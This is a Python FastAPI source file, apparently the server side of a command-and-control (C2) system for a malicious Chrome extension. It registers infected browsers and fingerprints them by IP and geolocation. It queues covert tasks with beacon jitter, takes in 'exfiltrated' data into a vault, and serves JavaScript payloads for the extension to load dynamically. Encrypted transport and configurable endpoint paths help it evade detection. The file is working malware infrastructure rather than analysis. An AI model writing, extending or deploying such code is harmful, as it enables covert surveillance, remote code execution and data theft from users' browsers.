"""
Agent API 路由 - 供 Chrome 扩展调用（路径由 settings 配置，非 /agent/*）
"""
from fastapi import APIRouter, Request, HTTPException
from fastapi.responses import JSONResponse
from datetime import datetime
from typing import Any, List, Optional
import uuid
import secrets

from core.database import db, Database
from core.config import settings
from models.schemas import (
    AgentRegisterRequest,
    AgentRegisterResponse,
    AgentHeartbeatRequest,
    AgentHeartbeatResponse,
    AgentExfilRequest,
    AgentExfilResponse,
    BeaconSettingsOut,
    TaskStatus,
)
from models.domain import AgentDocument, VaultDocument
from services import agent_lexicon as lex
from services.agent_lexicon import encode_action
from services.agent_transport_crypto import parse_agent_http_body, maybe_encrypt_agent_response
from services.ip_geo import is_public_routable_ipv4, lookup_ip_geo_fields
from services.ws_hub import hub
from services.client_ip import get_client_ip
from services.payload_store import get_payload
from services.agent_request_auth import verify_agent_http_auth
from services.noise_config import get_noise_rules_with_hash

router = APIRouter()


def _geo_fields_for_ip(ip: str) -> dict:
    return lookup_ip_geo_fields(ip)


def _normalize_public_ip(v: Optional[str]) -> Optional[str]:
    if v is None:
        return None
    s = str(v).strip()
    if not s or len(s) > 45:
        return None
    if not is_public_routable_ipv4(s):
        return None
    return s


def _normalize_extension_name(v: Any) -> Optional[str]:
    if v is None:
        return None
    s = str(v).strip()
    if not s:
        return None
    return s[:256]


def _normalize_local_ips(raw: Any) -> List[str]:
    if not raw:
        return []
    if not isinstance(raw, list):
        return []
    out: List[str] = []
    seen = set()
    for x in raw[:24]:
        s = str(x).strip()
        if not s or len(s) > 45:
            continue
        if s in seen:
            continue
        seen.add(s)
        out.append(s)
    return out


def _geo_fields_for_agent(public_ip: Optional[str], connection_ip: str) -> dict:
    """国旗/离线库：优先公网出口 IP，否则回退到对 C2 可见的连入 IP（若为公网）。"""
    p = _normalize_public_ip(public_ip)
    target = p or ""
    if not target:
        c = (connection_ip or "").strip()
        if c and is_public_routable_ipv4(c):
            target = c
    if not target:
        return {
            "geo_country": None,
            "geo_country_name": None,
            "geo_region": None,
            "geo_city": None,
        }
    d = _geo_fields_for_ip(target)
    if not d:
        return {
            "geo_country": None,
            "geo_country_name": None,
            "geo_region": None,
            "geo_city": None,
        }
    return d


def _effective_public_for_geo(
    sent: Optional[str],
    sent_was_in_payload: bool,
    stored: Any,
) -> Optional[str]:
    if sent_was_in_payload:
        return _normalize_public_ip(sent)
    return _normalize_public_ip(stored if isinstance(stored, str) else None)


def _telemetry_from_register(reg: AgentRegisterRequest) -> dict:
    d = {}
    if reg.timezone:
        d["timezone"] = reg.timezone
    if reg.timezone_offset_minutes is not None:
        d["timezone_offset_minutes"] = reg.timezone_offset_minutes
    if reg.hb_base_ms is not None:
        d["hb_base_ms"] = reg.hb_base_ms
    if reg.hb_jitter_ms is not None:
        d["hb_jitter_ms"] = reg.hb_jitter_ms
    return d


def _telemetry_from_heartbeat(hb: AgentHeartbeatRequest) -> dict:
    """心跳不再用客户端覆盖 hb_*（由注册初值 + 控制台 Beacon 配置为准，经响应 beacon 下发）。"""
    d = {}
    if hb.timezone:
        d["timezone"] = hb.timezone
    if hb.timezone_offset_minutes is not None:
        d["timezone_offset_minutes"] = hb.timezone_offset_minutes
    return d


def _hb_int_or_none(v: Any) -> Optional[int]:
    if v is None:
        return None
    try:
        return int(v)
    except (TypeError, ValueError):
        return None

_EP_R = "/" + settings.AGENT_EP_REGISTER.strip("/")
_EP_H = "/" + settings.AGENT_EP_HEARTBEAT.strip("/")
_EP_X = "/" + settings.AGENT_EP_EXFIL.strip("/")
_EP_I = "/" + settings.AGENT_EP_EXFIL.strip("/")


async def _read_agent_json(request: Request) -> dict:
    raw = await request.body()
    try:
        data = parse_agent_http_body(raw)
    except ValueError as e:
        if str(e) == "enc_required":
            raise HTTPException(
                status_code=400,
                detail="服务端已启用 Agent 传输加密，请使用加密请求体或重新生成扩展",
            ) from e
        raise HTTPException(status_code=400, detail="无效的请求体") from e
    if not isinstance(data, dict):
        raise HTTPException(status_code=400, detail="无效的请求体")
    aid = str(data.get("agent_id") or "").strip()
    if not aid:
        raise HTTPException(status_code=400, detail="agent_id 缺失")
    verify_agent_http_auth(request, raw, aid)
    return data


def _agent_resp(data: dict) -> JSONResponse:
    return JSONResponse(content=maybe_encrypt_agent_response(data))


def _new_agent_token() -> str:
    return secrets.token_urlsafe(24)


@router.post(_EP_R)
async def register_agent(http_request: Request):
    """Agent 注册（可选 AES-GCM 外包 JSON）"""
    try:
        payload = await _read_agent_json(http_request)
        reg = AgentRegisterRequest.model_validate(payload)
    except HTTPException:
        raise
    except Exception:
        return _agent_resp(AgentRegisterResponse(success=False, message="", c=lex.A002).model_dump())

    try:
        agents_collection = db.get_collection("agents")
        blocks_collection = db.get_collection("agent_blocks")

        client_ip = get_client_ip(http_request)

        if await blocks_collection.find_one({"agent_id": reg.agent_id}):
            return _agent_resp(
                AgentRegisterResponse(
                    success=False,
                    message="",
                    c=lex.A001,
                ).model_dump()
            )

        existing = await agents_collection.find_one({"agent_id": reg.agent_id})
        reg_set = reg.model_dump(exclude_unset=True)
        reg_has_pub = "public_ip" in reg_set
        reg_has_loc = "local_ips" in reg_set

        if existing:
            stored_token = str(existing.get("auth_token") or "").strip()
            req_token = str(reg.agent_token or "").strip()
            if stored_token and req_token != stored_token:
                return _agent_resp(
                    AgentRegisterResponse(
                        success=False,
                        message="",
                        c=lex.A001,
                    ).model_dump()
                )
            issue_token = stored_token or req_token or _new_agent_token()
            update_data = {
                "ip": client_ip,
                "user_agent": reg.user_agent,
                "os": reg.os,
                "last_seen": datetime.now().timestamp(),
                "auth_token": issue_token,
            }
            if reg.browser:
                update_data["browser"] = reg.browser
            if reg.language:
                update_data["language"] = reg.language
            if reg.timezone:
                update_data["timezone"] = reg.timezone
            if reg.screen_resolution:
                update_data["screen_resolution"] = reg.screen_resolution
            if reg.platform:
                update_data["platform"] = reg.platform
            _ext_n = _normalize_extension_name(reg.extension_name)
            if _ext_n:
                update_data["extension_name"] = _ext_n
            update_data.update(_telemetry_from_register(reg))
            if reg_has_pub:
                update_data["public_ip"] = _normalize_public_ip(reg.public_ip)
            if reg_has_loc:
                update_data["local_ips"] = _normalize_local_ips(reg.local_ips)
            eff_pub = _effective_public_for_geo(
                reg.public_ip, reg_has_pub, existing.get("public_ip")
            )
            update_data.update(_geo_fields_for_agent(eff_pub, client_ip))

            await agents_collection.update_one(
                {"agent_id": reg.agent_id},
                {"$set": update_data},
            )
            return _agent_resp(
                AgentRegisterResponse(success=True, message="ok", agent_token=issue_token).model_dump()
            )

        seq = await Database.next_agent_seq()
        agent_doc = AgentDocument(
            agent_id=reg.agent_id,
            ip=client_ip,
            user_agent=reg.user_agent,
            os=reg.os,
            last_seen=datetime.now().timestamp(),
            created_at=datetime.now().timestamp(),
            browser=reg.browser,
            language=reg.language,
            timezone=reg.timezone,
            screen_resolution=reg.screen_resolution,
            platform=reg.platform,
            seq=seq,
        )
        ins = agent_doc.to_dict()
        issue_token = str(reg.agent_token or "").strip() or _new_agent_token()
        ins["auth_token"] = issue_token
        ins.update(_telemetry_from_register(reg))
        if reg_has_pub:
            ins["public_ip"] = _normalize_public_ip(reg.public_ip)
        if reg_has_loc:
            ins["local_ips"] = _normalize_local_ips(reg.local_ips)
        eff_pub_ins = _effective_public_for_geo(reg.public_ip, reg_has_pub, None)
        ins.update(_geo_fields_for_agent(eff_pub_ins, client_ip))
        _ext_ins = _normalize_extension_name(reg.extension_name)
        if _ext_ins:
            ins["extension_name"] = _ext_ins
        await agents_collection.insert_one(ins)
        return _agent_resp(
            AgentRegisterResponse(success=True, message="ok", agent_token=issue_token).model_dump()
        )
    except Exception:
        return _agent_resp(AgentRegisterResponse(success=False, message="", c=lex.A002).model_dump())


@router.post(_EP_H)
async def heartbeat(http_request: Request):
    """Agent 心跳（可选 AES-GCM 外包 JSON）"""
    try:
        payload = await _read_agent_json(http_request)
        hb = AgentHeartbeatRequest.model_validate(payload)
    except HTTPException:
        raise
    except Exception:
        return _agent_resp(AgentHeartbeatResponse(tasks=[]).model_dump())

    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")
        blocks_collection = db.get_collection("agent_blocks")

        client_ip = get_client_ip(http_request)

        current_time = datetime.now().timestamp()

        blocked = await blocks_collection.find_one({"agent_id": hb.agent_id})
        if blocked:
            return _agent_resp(
                AgentHeartbeatResponse(
                    tasks=[
                        {
                            "task_id": str(uuid.uuid4()),
                            "action": encode_action("self_stop"),
                            "payload": {"c": lex.H001, "reason": "revoked"},
                        }
                    ]
                ).model_dump()
            )

        hb_set = hb.model_dump(exclude_unset=True)
        hb_has_pub = "public_ip" in hb_set
        hb_has_loc = "local_ips" in hb_set
        hb_has_screen = "screen_resolution" in hb_set
        hb_has_ext = "extension_name" in hb_set
        doc_before = await agents_collection.find_one({"agent_id": hb.agent_id})
        if doc_before:
            stored_token = str(doc_before.get("auth_token") or "").strip()
            req_token = str(hb.agent_token or "").strip()
            if stored_token and req_token != stored_token:
                return _agent_resp(AgentHeartbeatResponse(tasks=[]).model_dump())

        hb_patch = {"last_seen": current_time, "ip": client_ip}
        hb_patch.update(_telemetry_from_heartbeat(hb))
        if hb_has_screen:
            hb_patch["screen_resolution"] = hb.screen_resolution
        if hb_has_pub:
            hb_patch["public_ip"] = _normalize_public_ip(hb.public_ip)
        if hb_has_loc:
            hb_patch["local_ips"] = _normalize_local_ips(hb.local_ips)
        if hb_has_ext:
            _ext_h = _normalize_extension_name(hb.extension_name)
            if _ext_h:
                hb_patch["extension_name"] = _ext_h
        eff_pub_hb = _effective_public_for_geo(
            hb.public_ip,
            hb_has_pub,
            (doc_before or {}).get("public_ip"),
        )
        hb_patch.update(_geo_fields_for_agent(eff_pub_hb, client_ip))
        upd = await agents_collection.update_one(
            {"agent_id": hb.agent_id},
            {"$set": hb_patch},
        )
        if upd.matched_count == 0:
            return _agent_resp(AgentHeartbeatResponse(tasks=[]).model_dump())

        pending_tasks = await tasks_collection.find(
            {"agent_id": hb.agent_id, "status": "pending"}
        ).to_list(length=100)

        task_list: List[dict] = []
        for task in pending_tasks:
            task_id = task.get("task_id")
            if task_id:
                await tasks_collection.update_one(
                    {"task_id": task_id},
                    {"$set": {"status": "processing"}},
                )
                task_info = {
                    "task_id": task.get("task_id"),
                    "action": encode_action(task.get("action", "")),
                    "payload": task.get("payload", {}),
                }
                task_list.append(task_info)

        doc_after = await agents_collection.find_one({"agent_id": hb.agent_id})
        beacon_out: Optional[BeaconSettingsOut] = None
        if doc_after:
            bb = _hb_int_or_none(doc_after.get("hb_base_ms")) or 5000
            bj = _hb_int_or_none(doc_after.get("hb_jitter_ms"))
            if bj is None:
                bj = 0
            beacon_out = BeaconSettingsOut(
                hb_base_ms=max(3000, bb),
                hb_jitter_ms=max(0, bj),
            )

        ws_connect = hub.has_operator_waiting(hb.agent_id)

        resp_data = AgentHeartbeatResponse(
            tasks=task_list, beacon=beacon_out, ws_connect=ws_connect if ws_connect else None
        ).model_dump(exclude_none=True)

        client_ncv = str(hb_set.get("ncv") or "")
        noise_rules, noise_hash = await get_noise_rules_with_hash()
        if client_ncv != noise_hash:
            resp_data["ncfg"] = noise_rules
            resp_data["ncv"] = noise_hash

        return _agent_resp(resp_data)

    except Exception:
        return _agent_resp(AgentHeartbeatResponse(tasks=[]).model_dump())


@router.post(_EP_X)
async def exfiltrate_data(http_request: Request):
    """Agent 数据回传（可选 AES-GCM 外包 JSON）"""
    try:
        payload = await _read_agent_json(http_request)
        xf = AgentExfilRequest.model_validate(payload)
    except HTTPException:
        raise
    except Exception:
        return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E105).model_dump())

    try:
        vault_collection = db.get_collection("vault")
        tasks_collection = db.get_collection("tasks")

        task = await tasks_collection.find_one({"task_id": xf.task_id})
        if not task:
            return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E104).model_dump())

        agent_id = task.get("agent_id")
        if str(agent_id or "") != str(xf.agent_id or ""):
            return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E104).model_dump())
        ag = await db.get_collection("agents").find_one({"agent_id": str(xf.agent_id)})
        if not ag:
            return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E104).model_dump())
        if str(ag.get("auth_token") or "").strip() != str(xf.agent_token or "").strip():
            return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E104).model_dump())

        vault_doc = VaultDocument(
            task_id=xf.task_id,
            agent_id=agent_id,
            data_type=xf.status.value if isinstance(xf.status, TaskStatus) else xf.status,
            data=xf.data,
        )
        await vault_collection.insert_one(vault_doc.to_dict())

        status_value = xf.status.value if isinstance(xf.status, TaskStatus) else xf.status
        await tasks_collection.update_one(
            {"task_id": xf.task_id},
            {"$set": {"status": status_value}},
        )

        return _agent_resp(AgentExfilResponse(success=True, message="ok").model_dump())

    except Exception:
        return _agent_resp(AgentExfilResponse(success=False, message="", c=lex.E105).model_dump())


@router.get(_EP_I + "/payload/{opcode}")
async def get_payload_code(opcode: int):
    """Agent 动态加载 payload（JavaScript 函数代码）。"""
    try:
        code = get_payload(opcode)
        if not code:
            raise HTTPException(status_code=404, detail="opcode not found")
        return _agent_resp({"code": code})
    except HTTPException:
        raise
    except Exception:
        raise HTTPException(status_code=500, detail="payload error")
